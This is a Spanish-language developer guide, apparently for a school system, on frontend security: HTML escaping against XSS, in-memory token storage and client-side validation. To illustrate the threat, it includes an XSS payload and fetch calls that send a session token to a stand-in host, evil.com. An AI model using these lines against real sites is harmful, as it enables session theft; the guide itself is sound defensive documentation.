<html><head></head><body><h1>Seguridad Frontend</h1>
<h2>Resumen</h2>
<p>El frontend implementa múltiples capas de defensa que trabajan en conjunto con las validaciones del backend. Ninguna medida de seguridad del frontend reemplaza a las del backend — son complementarias.</p>
<hr>
<h2>XSS — Cross-Site Scripting</h2>
<h3>El problema</h3>
<p>Si un dato del backend se inyecta directamente en <code>innerHTML</code>, un atacante que logre guardar código malicioso en la base de datos podría ejecutarlo en el navegador de todos los usuarios.</p>
<p><strong>Ejemplo de ataque:</strong>
Si el nombre de un estudiante en la BD fuera <code>&lt;img src=x onerror="fetch('https://evil.com/?token='+localStorage.token)"&gt;</code>, ese código se ejecutaría al renderizar la lista de alumnos.</p>
<h3>La solución: la función s()</h3>
<pre><code class="language-js">function s(val) {
    if (val === null || val === undefined) return '';
    return String(val)
        .replace(/&amp;/g, '&amp;amp;')
        .replace(/&lt;/g, '&amp;lt;')
        .replace(/&gt;/g, '&amp;gt;')
        .replace(/"/g, '&amp;quot;')
        .replace(/'/g, '&amp;#39;');
}
</code></pre>
<p>Todo dato del backend que se inyecta en HTML pasa por <code>s()</code>. Los caracteres especiales se convierten en entidades HTML inofensivas — el nombre malicioso del ejemplo se mostraría literalmente como texto, sin ejecutarse.</p>
<h3>Regla de oro</h3>
<pre><code class="language-js">// ✅ Correcto
html += `&lt;td&gt;${s(alumno.nombre)}&lt;/td&gt;`;

// ❌ Nunca hacer esto
html += `&lt;td&gt;${alumno.nombre}&lt;/td&gt;`;
</code></pre>
<hr>
<h2>Almacenamiento seguro del token</h2>
<h3>Por qué no localStorage</h3>
<p><code>localStorage</code> es accesible por cualquier JavaScript que corra en la página. Si existe una vulnerabilidad XSS (aunque sea mínima), el token puede ser robado.</p>
<pre><code class="language-js">// Esto es lo que un atacante haría si el token estuviera en localStorage:
fetch('https://evil.com/steal?token=' + localStorage.getItem('token'));
</code></pre>
<h3>Por qué sí memoria (store.js)</h3>
<p>El token vive en una variable JavaScript normal en <code>store.js</code>. Es inaccesible desde la consola del navegador o desde scripts externos (a menos que ya tengan XSS completo, en cuyo caso el daño ya está hecho de todas formas).</p>
<pre><code class="language-js">// El atacante no puede hacer esto:
fetch('https://evil.com/steal?token=' + store._state.token);
// _state es privado al módulo
</code></pre>
<h3>Consecuencias aceptadas</h3>
<ul>
<li>Al recargar la página, el usuario debe hacer login nuevamente</li>
<li>Al cerrar el navegador, la sesión termina</li>
</ul>
<p>Estas son consecuencias deseables para un sistema escolar.</p>
<hr>
<h2>Validaciones del lado cliente</h2>
<p>Las validaciones del frontend son para <strong>experiencia de usuario</strong>, no para seguridad. El backend valida todo nuevamente.</p>

Validación | Frontend | Backend
-- | -- | --
Campos obligatorios | ✅ | ✅
Límite de 500 chars | ✅ (maxlength) | ✅
Fecha límite futura | ✅ | ✅
Fecha inicio ≤ fecha fin | ✅ | —
Rango de notas | — | ✅
Estudiante en el curso | — | ✅
Curso del docente | — | ✅


<hr>
<h2>Buenas prácticas en el código</h2>
<h3>No usar <code>eval()</code> ni <code>Function()</code></h3>
<p>Ningún lugar del código usa evaluación dinámica de strings como código.</p>
<h3>No usar <code>innerHTML</code> con strings sin sanitizar</h3>
<p>Toda inyección de datos externos pasa por <code>s()</code>.</p>
<h3>Event listeners en lugar de atributos inline</h3>
<pre><code class="language-js">// ✅ Correcto
btn.addEventListener('click', handleClick);

// ❌ Evitar (excepto donde es necesario para filtros dinámicos)
// &lt;button onclick="handleClick()"&gt;
</code></pre>
<p>La única excepción son los filtros de tabla generados dinámicamente que usan <code>onchange="window.ui.filtrarTabla(...)"</code>.</p></body></html>